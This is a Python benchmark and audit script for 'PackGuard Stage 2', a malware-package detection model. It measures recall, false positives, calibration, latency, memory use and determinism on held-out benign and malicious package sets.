            "os.environ['CUDA_VISIBLE_DEVICES'] = ''",
            f"sys.path.insert(0, {str(V71_DIR)!r})",
            "from stage2_filter import PackGuardStage2Model",
            f"m = PackGuardStage2Model(model_dir=Path({model_dir_str!r}), threshold={model_thresh}, threads=3, enable_cache=True, cache_max_entries=128000)",
            "m.predict('module.exports = (a, b) => a + b;')",
            "ids512 = [[1] * 512]",
            "m._run_onnx_tokens_batch(m.scout_session, 'scout', m.scout_inputs, m.scout_outputs, ids512, 1, True, False, True)",
            "m._run_onnx_tokens_batch(m.beast_session, 'beast', m.beast_inputs, m.beast_outputs, ids512, 1, True, True, True)",
            "if m.titan_session is not None:",
            "    m._run_onnx_tokens_batch(m.titan_session, 'titan', m.titan_inputs, m.titan_outputs, ids512, 1, True, True, True)",
            "hwm = None",
            "if sys.platform.startswith('linux'):",
            "    for ln in open('/proc/self/status'):",
            "        if ln.startswith('VmHWM:'):",
            "            hwm = round(int(ln.split()[1]) / 1024.0, 2); break",
            "if hwm is None and sys.platform == 'win32':",
            "    import ctypes, ctypes.wintypes as wt",
            "    class PMC(ctypes.Structure):",
            "        _fields_ = [('cb', wt.DWORD), ('PageFaultCount', wt.DWORD), ('PeakWorkingSetSize', ctypes.c_size_t), ('WorkingSetSize', ctypes.c_size_t), ('QuotaPeakPagedPoolUsage', ctypes.c_size_t), ('QuotaPagedPoolUsage', ctypes.c_size_t), ('QuotaPeakNonPagedPoolUsage', ctypes.c_size_t), ('QuotaNonPagedPoolUsage', ctypes.c_size_t), ('PagefileUsage', ctypes.c_size_t), ('PeakPagefileUsage', ctypes.c_size_t)]",
            "    pmc = PMC(); pmc.cb = ctypes.sizeof(PMC)",
            "    k32 = ctypes.windll.kernel32; k32.GetCurrentProcess.restype = ctypes.c_void_p",
            "    psapi = ctypes.windll.psapi; psapi.GetProcessMemoryInfo.argtypes = [ctypes.c_void_p, ctypes.c_void_p, wt.DWORD]; psapi.GetProcessMemoryInfo.restype = wt.BOOL",
            "    psapi.GetProcessMemoryInfo(k32.GetCurrentProcess(), ctypes.byref(pmc), pmc.cb)",
            "    hwm = round(pmc.PeakWorkingSetSize / (1024.0 * 1024.0), 2)",
            "if hwm is None:",
            "    import resource",
            "    ru = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss",
            "    hwm = round(ru / 1024.0, 2) if sys.platform.startswith('linux') else round(ru / (1024.0 * 1024.0), 2)",
            "print(hwm)",
        ])
        out_rss = subprocess.check_output([sys.executable, "-"], input=probe_py, text=True, stderr=subprocess.PIPE, timeout=90).strip()
        if out_rss:
            iso_rss_mb = float(out_rss.splitlines()[-1])
    except Exception as exc:
        print(f"  [WARN] Isolated 3-thread RSS probe failed ({exc})", flush=True)

    titan_stress = run_titan_stress_audit(s_model, ben_items, known_items, new_items, cat_map or {}, common_mod, rng)

    return {
        "transformed_benign_500": transform_results,
        "fresh_unseen_audit": fresh_audit_summary,
        "fresh_heldout_v7_1": fresh_heldout_summary,
        "benign_hook_probes_14_fps": hook_14_fps,
        "whole_pkg_coverage_pct": round(100.0 * full_cov / max(1, min(500, len(ben_items))), 2),
        "single_pkg_3thr_latency_ms": {
            "benign_median_ms": round(float(np.median(ben_lat_single)), 2),
            "benign_mean_ms": round(float(np.mean(ben_lat_single)), 2),
            "benign_p95_ms": round(float(np.percentile(ben_lat_single, 95)), 2),
            "malware_median_ms": round(float(np.median(mal_lat_single)), 2),
            "mixed_median_ms": round(float(np.median(all_single)), 2),
            "mixed_p95_ms": round(float(np.percentile(all_single, 95)), 2),
            "tier_exit_counts": dict(tier_counts),
        },
        "titan_stress_audit": titan_stress,
        "single_model_3thr_peak_rss_mb": iso_rss_mb,
        "peak_rss_mb": _get_peak_rss_mb(),
    }


def main() -> None:
    parser = argparse.ArgumentParser(description="PackGuard Stage 2 v8 Full Sandbox Benchmark + Audit.")
    parser.add_argument("--repo-dir", default="/home/USER/PackGuard")
    parser.add_argument("--work-dir", default="/home/USER/v7_1_sandbox")
    parser.add_argument("--heldout-dir", default="/home/USER/v6_sandbox/heldout")
    parser.add_argument("--heldout-tar", default="")
    parser.add_argument("--max-per-set", type=int, default=0)
    parser.add_argument("--model-dir", default="/home/USER/v8_sandbox/output/model_int8")
    parser.add_argument("--out-json", default="/home/USER/v8_sandbox/output/results.json")
    parser.add_argument("--audit-json", default="/home/USER/v8_sandbox/output/audit_report.json")
    parser.add_argument("--threshold", type=float, default=None)
    parser.add_argument("--threads", type=int, default=min(16, os.cpu_count() or 4))
    parser.add_argument("--workers", type=int, default=12)
    parser.add_argument("--worker-threads", type=int, default=4)
    parser.add_argument("--batch-size", type=int, default=32)
    args = parser.parse_args()

    repo = Path(args.repo_dir).resolve()
    heldout = Path(args.heldout_dir).resolve()
    work = Path(args.work_dir).resolve()
    model = PackGuardStage2Model(model_dir=Path(args.model_dir).resolve(), threshold=args.threshold, threads=args.threads)

    print("=== PackGuard Stage 2 v8 Full Linux Sandbox Benchmark ===")
    st_code = run_self_test(model)
    cat_map = _infer_category_from_manifests(repo)

    if args.heldout_tar:
        print(f"  Loading heldout directly from `{args.heldout_tar}` (max_per_set={args.max_per_set or 'all'})...", flush=True)
        recs_map = _load_records_from_heldout_tar(Path(args.heldout_tar).resolve(), max_per_set=args.max_per_set)
        ben_items, known_items, new_items = recs_map["benign"], recs_map["known"], recs_map["new"]
        ben_rows, ben_lat = _score_records(model, ben_items, batch_size=args.batch_size, label_tag="BENIGN", workers=args.workers, worker_threads=args.worker_threads)
        known_rows, known_lat = _score_records(model, known_items, batch_size=args.batch_size, label_tag="KNOWN", workers=args.workers, worker_threads=args.worker_threads)
        new_rows, new_lat = _score_records(model, new_items, batch_size=args.batch_size, label_tag="NEW", workers=args.workers, worker_threads=args.worker_threads)
    else:
        ben_items = _discover_flat_dirs(heldout / "benign")
        known_items = _discover_flat_dirs(heldout / "known")
        new_items = _discover_flat_dirs(heldout / "new")
        if args.max_per_set > 0:
            rng_s = random.Random(42)
            ben_items = ben_items[: args.max_per_set] if len(ben_items) <= args.max_per_set else sorted(rng_s.sample(ben_items, args.max_per_set))
            known_items = known_items[: args.max_per_set] if len(known_items) <= args.max_per_set else sorted(rng_s.sample(known_items, args.max_per_set))
            new_items = new_items[: args.max_per_set] if len(new_items) <= args.max_per_set else sorted(rng_s.sample(new_items, args.max_per_set))
        ben_rows, ben_lat = _score_package_dirs(model, ben_items, batch_size=args.batch_size, label_tag="BENIGN", workers=args.workers, worker_threads=args.worker_threads)
        known_rows, known_lat = _score_package_dirs(model, known_items, batch_size=args.batch_size, label_tag="KNOWN", workers=args.workers, worker_threads=args.worker_threads)
        new_rows, new_lat = _score_package_dirs(model, new_items, batch_size=args.batch_size, label_tag="NEW", workers=args.workers, worker_threads=args.worker_threads)

    y_true = np.array([0] * len(ben_rows) + [1] * len(known_rows) + [1] * len(new_rows), dtype=np.int64)
    y_score = np.array([r["prob"] for r in ben_rows + known_rows + new_rows], dtype=np.float64)
    y_raw = np.array([r["raw_max_prob"] for r in ben_rows + known_rows + new_rows], dtype=np.float64)

    overall_m = evaluate_metrics_at_threshold(y_true, y_score, model.threshold)
    raw_overall_m = evaluate_metrics_at_threshold(y_true, y_raw, model.threshold)
    cal_metrics = compute_ece_and_brier(y_true, y_score)
    known_flagged = sum(1 for r in known_rows if r["flagged"])
    new_flagged = sum(1 for r in new_rows if r["flagged"])
    ben_flagged = sum(1 for r in ben_rows if r["flagged"])
    zero_chunk_mal = sum(1 for r in known_rows + new_rows if r["chunks"] == 0)
    all_lat = np.array(ben_lat + known_lat + new_lat, dtype=np.float64)

    per_cat: Dict[str, Dict[str, int]] = defaultdict(lambda: {"total": 0, "flagged": 0})
    stub_cats = {"known/encoded_loader", "new/eval_decode", "new/hex_loader"}
    wrapper_stub_cats = stub_cats | {"known/multi_stage", "known/padded_loader", "new/obfuscated_loader", "new/obfuscated"}
    is_real_mal_mask: List[bool] = []
    is_real_mal_7_mask: List[bool] = []
    stub_counts: Dict[str, Dict[str, int]] = {sc: {"total": 0, "flagged_050": 0, "flagged_062": 0} for sc in stub_cats}
    for prefix, rows in (("known", known_rows), ("new", new_rows)):
        for r in rows:
            cat = cat_map.get((prefix, r["package"]), "unmapped")
            ckey = f"{prefix}/{cat}"
            per_cat[ckey]["total"] += 1
            if r["flagged"]:
                per_cat[ckey]["flagged"] += 1
            is_real_mal_7_mask.append(ckey not in wrapper_stub_cats)
            if ckey in stub_cats:
                is_real_mal_mask.append(False)
                stub_counts[ckey]["total"] += 1
                if r["flagged"]:
                    stub_counts[ckey]["flagged_050"] += 1
                if r["tier_used"] == "tier1_scout_malware" or (r["tier_used"] != "tier1_scout_benign" and r["prob"] >= 0.62):
                    stub_counts[ckey]["flagged_062"] += 1
            else:
                is_real_mal_mask.append(True)

    cat_summary = {
        k: {"total": v["total"], "flagged": v["flagged"], "recall_pct": round(100.0 * v["flagged"] / max(1, v["total"]), 2)}
        for k, v in sorted(per_cat.items(), key=lambda kv: kv[1]["flagged"] / max(1, kv[1]["total"]))
    }

    tier_breakdown: Dict[str, Dict[str, int]] = defaultdict(lambda: {"benign": 0, "known": 0, "new": 0, "flagged_benign": 0, "flagged_known": 0, "flagged_new": 0, "total": 0})
    for set_k, rows in (("benign", ben_rows), ("known", known_rows), ("new", new_rows)):
        for r in rows:
            tu = str(r.get("tier_used") or "unknown")
            tier_breakdown[tu][set_k] += 1
            tier_breakdown[tu]["total"] += 1
            if r["flagged"]:
                tier_breakdown[tu][f"flagged_{set_k}"] += 1
    total_all = max(1, len(ben_rows) + len(known_rows) + len(new_rows))
    full_set_tier_breakdown = {
        k: {**v, "pct_of_total": round(100.0 * v["total"] / total_all, 2)}
        for k, v in sorted(tier_breakdown.items())
    }

    titan_cat_tmp: Dict[str, Dict[str, int]] = defaultdict(lambda: {"routed": 0, "flagged": 0})
    for set_k, rows in (("benign", ben_rows), ("known", known_rows), ("new", new_rows)):
        for r in rows:
            if r.get("tier_used") == "tier3_titan_judge":
                ckey = "benign" if set_k == "benign" else f"{set_k}/{cat_map.get((set_k, r['package']), 'unmapped')}"
                titan_cat_tmp[ckey]["routed"] += 1
                if r["flagged"]:
                    titan_cat_tmp[ckey]["flagged"] += 1
    titan_tier_per_category = {
        k: {**v, "flag_rate_pct": round(100.0 * v["flagged"] / max(1, v["routed"]), 2)}
        for k, v in sorted(titan_cat_tmp.items(), key=lambda kv: -kv[1]["routed"])
        if v["routed"] >= 10
    }

    def _pinned_preds(rows: List[Dict[str, Any]], thr: float) -> np.ndarray:
        out = []
        for r in rows:
            tu = r.get("tier_used")
            if tu == "tier1_scout_malware":
                out.append(1)
            elif tu == "tier1_scout_benign":
                out.append(0)
            else:
                out.append(1 if r["prob"] >= thr else 0)
        return np.array(out, dtype=np.int64)

    real_mask_arr = np.array(is_real_mal_mask, dtype=bool)
    real_7_mask_arr = np.array(is_real_mal_7_mask, dtype=bool)
    n_known = len(known_rows)
    known_real_mask = real_mask_arr[:n_known]
    new_real_mask = real_mask_arr[n_known:]
    known_real_7_mask = real_7_mask_arr[:n_known]
    new_real_7_mask = real_7_mask_arr[n_known:]

    def _pinned_row(thr: float) -> Dict[str, Any]:
        bp = _pinned_preds(ben_rows, thr)
        kp = _pinned_preds(known_rows, thr)
        np_ = _pinned_preds(new_rows, thr)
        mp = np.concatenate([kp, np_])
        real_kp = kp[known_real_mask]
        real_np = np_[new_real_mask]
        real_mp = mp[real_mask_arr]
        return {
            "threshold": thr,
            "benign_fp": int(bp.sum()),
            "benign_fpr_pct": round(100.0 * float(bp.mean()), 2),
            "known_recall_pct": round(100.0 * float(kp.mean()), 2),
            "new_recall_pct": round(100.0 * float(np_.mean()), 2),
            "all_mal_recall_pct": round(100.0 * float(mp.mean()), 2),
            "known_no_stubs_recall_pct": round(100.0 * float(real_kp.mean()), 2),
            "new_no_stubs_recall_pct": round(100.0 * float(real_np.mean()), 2),
            "real_malware_no_stubs_recall_pct": round(100.0 * float(real_mp.mean()), 2),
            "known_no_7_stubs_recall_pct": round(100.0 * float(kp[known_real_7_mask].mean()), 2),
            "new_no_7_stubs_recall_pct": round(100.0 * float(np_[new_real_7_mask].mean()), 2),
            "real_malware_no_7_stubs_recall_pct": round(100.0 * float(mp[real_7_mask_arr].mean()), 2),
            "stubs_flagged": int(mp[~real_mask_arr].sum()),
            "wrapper_7_stubs_flagged": int(mp[~real_7_mask_arr].sum()),
        }

    pinned_sweep = [_pinned_row(t) for t in (0.30, 0.40, 0.50, 0.62, 0.70, 0.80, 0.90)]
    p050 = next(x for x in pinned_sweep if x["threshold"] == 0.50)
    p062 = next(x for x in pinned_sweep if x["threshold"] == 0.62)

    result = {
        "benchmark": "PackGuard Stage 2 v8 — Real Linux Sandbox Evaluation (Fast 3-Stage Funnel + NeedleMIL)",
        "timestamp_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "cpu_model": _get_cpu_model(),
        "model": {
            "scout_file": model.scout_path.name if model.scout_path else None,
            "beast_file": model.beast_path.name if model.beast_path else None,
            "titan_file": model.titan_path.name if model.titan_path else None,
            "scout_sha256": _sha256(model.scout_path) if model.scout_path else None,
            "beast_sha256": _sha256(model.beast_path) if model.beast_path else None,
            "titan_sha256": _sha256(model.titan_path) if model.titan_path else None,
            "rules_override": False,
            "cascade_enabled": model.cascade_enabled,
            "tier3_enabled": model.tier3_enabled,
            "threshold": model.threshold,
        },
        "self_test_passed": (st_code == 0),
        "zero_chunk_malware_count": zero_chunk_mal,
        "overall": overall_m,
        "window_only_overall": raw_overall_m,
        "calibration": cal_metrics,
        "sets": {
            "benign": {"total": len(ben_rows), "false_alarms": ben_flagged, "fpr_pct": round(100.0 * ben_flagged / max(1, len(ben_rows)), 2), "benign_specificity_pct": round(100.0 * (len(ben_rows) - ben_flagged) / max(1, len(ben_rows)), 2)},
            "known": {"total": len(known_rows), "flagged": known_flagged, "recall_pct": round(100.0 * known_flagged / max(1, len(known_rows)), 2)},
            "new": {"total": len(new_rows), "flagged": new_flagged, "recall_pct": round(100.0 * new_flagged / max(1, len(new_rows)), 2)},
        },
        "real_malware_without_stubs": {
            "total_real": int(real_mask_arr.sum()),
            "total_known_real": int(known_real_mask.sum()),
            "total_new_real": int(new_real_mask.sum()),
            "at_0_50": p050,
            "at_0_62": p062,
        },
        "real_malware_without_7_wrapper_stubs": {
            "total_real": int(real_7_mask_arr.sum()),
            "total_known_real": int(known_real_7_mask.sum()),
            "total_new_real": int(new_real_7_mask.sum()),
            "at_0_50": p050["real_malware_no_7_stubs_recall_pct"],
            "at_0_62": p062["real_malware_no_7_stubs_recall_pct"],
            "known_at_0_50": p050["known_no_7_stubs_recall_pct"],
            "new_at_0_50": p050["new_no_7_stubs_recall_pct"],
            "stubs_flagged_at_0_50": p050["wrapper_7_stubs_flagged"],
        },
        "stub_fixtures_1200": {
            "total": int((~real_mask_arr).sum()),
            "per_category": stub_counts,
        },
        "full_set_tier_breakdown": full_set_tier_breakdown,
        "titan_tier_per_category": titan_tier_per_category,
        "batched_cpu_latency_ms": {
            "median": round(float(np.median(all_lat)), 3),
            "mean": round(float(np.mean(all_lat)), 3),
            "p95": round(float(np.percentile(all_lat, 95)), 3),
        },
        "threshold_sweep": [evaluate_metrics_at_threshold(y_true, y_score, float(t)) for t in (0.30, 0.40, 0.50, 0.62, 0.70, 0.80, 0.90)],
        "threshold_sweep_pinned_scout": pinned_sweep,
        "per_category_recall": cat_summary,
        "sample_benign_false_positives": sorted([r for r in ben_rows if r["flagged"]], key=lambda x: -x["prob"])[:40],
        "sample_malware_false_negatives": sorted(
            [{**r, "set": "known"} for r in known_rows if not r["flagged"]] + [{**r, "set": "new"} for r in new_rows if not r["flagged"]],
            key=lambda x: x["prob"],
        )[:40],
    }

    Path(args.out_json).parent.mkdir(parents=True, exist_ok=True)
    Path(args.out_json).write_text(json.dumps(result, indent=2), encoding="utf-8")

    print("\n=== Running STAGE2_V6_FLAWS Audit, Determinism Check & 1-Pkg 3-Thread Speed Test ===")
    audit = run_transformed_benign_audit(model, ben_items, work / "dataset" / "fresh_unseen_audit.jsonl", known_items, new_items, repo, cat_map=cat_map)

    # Determinism check on up to 200 Judge-routed packages (enable_cache=False)
    det_model = PackGuardStage2Model(model_dir=Path(args.model_dir).resolve(), threshold=args.threshold, threads=3, enable_cache=False)
    judge_cands = [r["package"] for r in (ben_rows + known_rows + new_rows) if r.get("tier_used") == "tier3_titan_judge"][:200]
    item_lookup = {}
    for it in (ben_items[:2000] + known_items[:4000] + new_items[:2000]):
        nm = it["package"] if isinstance(it, dict) else it.name
        item_lookup[nm] = it
    det_items = [item_lookup[nm] for nm in judge_cands if nm in item_lookup][:100]
    flips = 0
    max_delta = 0.0
    for it in det_items:
        rec = it if isinstance(it, dict) else package_dir_to_record(it)
        d1 = det_model.predict_record_detailed(rec)
        d2 = det_model.predict_record_detailed(rec)
        if d1["flagged"] != d2["flagged"]:
            flips += 1
        max_delta = max(max_delta, abs(float(d1["prob"]) - float(d2["prob"])))
    audit["determinism_check"] = {"checked": len(det_items), "verdict_flips": flips, "max_prob_delta": round(max_delta, 7)}
    print(f"  [Determinism Check] checked={len(det_items)} | flips={flips} | max_prob_delta={max_delta:.7f}", flush=True)
    Path(args.audit_json).write_text(json.dumps(audit, indent=2), encoding="utf-8")

    print("\n================ FINAL v8 SANDBOX SUMMARY ================")
    print(f"  ROC-AUC            : {overall_m['roc_auc']:.5f}")
    print(f"  Benign Specificity : {result['sets']['benign']['benign_specificity_pct']:.2f}% ({len(ben_rows)-ben_flagged}/{len(ben_rows)}, FP={ben_flagged})")
    print(f"  Known Recall       : {result['sets']['known']['recall_pct']:.2f}% ({known_flagged}/{len(known_rows)}) | No-Stubs={p050['known_no_stubs_recall_pct']:.2f}%")
    print(f"  New Recall         : {result['sets']['new']['recall_pct']:.2f}% ({new_flagged}/{len(new_rows)}) | No-Stubs={p050['new_no_stubs_recall_pct']:.2f}%")
    print(f"  Real Mal No-Stubs  : {p050['real_malware_no_stubs_recall_pct']:.2f}% | Stubs Flagged={p050['stubs_flagged']}/1200")
    print(f"  Single-Pkg 3-Thr   : benign_med={audit['single_pkg_3thr_latency_ms']['benign_median_ms']} ms | mixed_med={audit['single_pkg_3thr_latency_ms']['mixed_median_ms']} ms")
    print(f"  Peak RSS           : single_model_3thr={audit['single_model_3thr_peak_rss_mb']:.1f} MB | process_max={audit['peak_rss_mb']:.1f} MB")


if __name__ == "__main__":
    main()
